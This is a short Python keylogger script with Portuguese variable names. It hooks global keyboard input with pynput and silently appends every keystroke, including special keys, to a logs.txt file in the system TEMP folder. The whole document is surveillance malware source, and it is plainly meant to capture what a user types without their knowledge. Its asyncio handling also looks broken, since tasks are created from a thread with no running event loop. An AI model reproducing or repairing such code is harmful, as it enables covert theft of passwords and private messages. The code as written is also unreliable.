from pynput.keyboard import Listener, Key
import asyncio
import os

async def escrever_teclas(tecla):
    diretorio_logs_temporarios = os.environ.get('TEMP')
    caminho_arquivo = os.path.join(diretorio_logs_temporarios, 'logs.txt')

    with open(caminho_arquivo, 'a') as arquivo:
        if isinstance(tecla, Key):
            if tecla == Key.enter:
                arquivo.write('\n')
            else:
                arquivo.write(f'[{tecla.name}]')
        else:
            arquivo.write(str(tecla))

def on_press(tecla):
    asyncio.create_task(escrever_teclas(tecla))

if __name__ == "__main__":
    with Listener(on_press=on_press) as listener:
        try:
            asyncio.get_event_loop().run_forever()
        except KeyboardInterrupt:
            pass
